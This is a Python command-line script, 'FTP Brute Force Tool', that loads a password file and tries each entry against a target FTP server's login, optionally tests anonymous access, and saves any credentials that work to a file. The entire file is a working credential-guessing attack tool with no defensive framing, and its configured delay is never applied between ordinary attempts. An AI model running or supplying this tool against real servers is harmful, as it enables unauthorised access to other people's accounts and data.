import ftplib
import argparse
import time
from colorama import init, Fore

init()

def attempt_login(host, port, username, password, timeout):
    try:
        ftp = ftplib.FTP()
        ftp.connect(host, port, timeout=timeout)
        ftp.login(username, password)
        ftp.quit()
        return True
    except ftplib.error_perm:
        return False
    except Exception as e:
        print(f"Unexpected error: {e}")
        return None

def cracker(host, port, username, password_file, timeout, delay, retry_attempts, output_file, anonymous):
    print(f"{Fore.CYAN}Target: {host}:{port}")
    print(f"Username: {username if username else '(anonymous)'}{Fore.RESET}")
    
    if anonymous:
        passwords = ['']
        username = username if username else ''
    else:
        try:
            with open(password_file, 'r', encoding='latin-1') as f:
                passwords = [line.rstrip('\n\r') for line in f]
        except FileNotFoundError:
            print(f"{Fore.RED}Password file not found: {password_file}{Fore.RESET}")
            return

    total = len(passwords)
    print(f"{Fore.YELLOW}Loaded {total} passwords\n{Fore.RESET}")

    for index, password in enumerate(passwords):
        attempt_count = 0
        result = None

        while attempt_count < retry_attempts:
            result = attempt_login(host, port, username, password, timeout)

            if not username:
                username = '(empty)'
            if not password:
                password = '(empty)'

            if result is True:
                print(f"{Fore.GREEN}SUCCESS [{index}/{total}] {username}:{password}{Fore.RESET}")
                with open(output_file, 'a') as f:
                    f.write(f"{host}:{port}|{username}|{password}|{time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                return
            elif result is False:
                break
            else:
                attempt_count += 1
                if attempt_count < retry_attempts:
                    print(f"{Fore.YELLOW}ERROR [{index}/{total}] {username}:{password} - Retry {attempt_count}/{retry_attempts}{Fore.RESET}")
                    time.sleep(2**(delay * attempt_count))
                else:
                    print(f"{Fore.YELLOW}ERROR [{index}/{total}] {username}:{password} - Max retries reached{Fore.RESET}")
                    break

    print(f"\n{Fore.RED}Attack completed. No valid credentials found.{Fore.RESET}")

def main():
    parser = argparse.ArgumentParser(description='FTP Brute Force Tool')
    parser.add_argument('-t', '--target', required=True, help='Target FTP host')
    parser.add_argument('-p', '--port', type=int, default=21, help='FTP port (default=21)')
    parser.add_argument('-u', '--username', default='', help='Username to test')
    parser.add_argument('-P', '--passwords', help='Password file')
    parser.add_argument('--anonymous', action='store_true', help='Test anonymous login')
    parser.add_argument('--timeout', type=int, default=10, help='Connection timeout in seconds (default=10)')
    parser.add_argument('--delay', type=float, default=0.5, help='Delay between attempts in seconds (default=0.5)')
    parser.add_argument('--retry', type=int, default=3, help='Retry attempts on connection errors (default=3)')
    parser.add_argument('--output', default='recon.txt', help='Output file to save to')

    args = parser.parse_args()

    if not args.anonymous and not args.passwords:
        parser.error("Either --anonymous or --passwords must be specified")

    print(f"\n{Fore.MAGENTA}{'='*60}")
    print(f"FTP Brute Force Tool")
    print(f"{'='*60}\n{Fore.RESET}")

    cracker(args.target, args.port, args.username, args.passwords, args.timeout, args.delay, args.retry, args.output, args.anonymous)

    print(f"\n{Fore.MAGENTA}{'='*60}\n{Fore.RESET}")

if __name__ == "__main__":
    main()
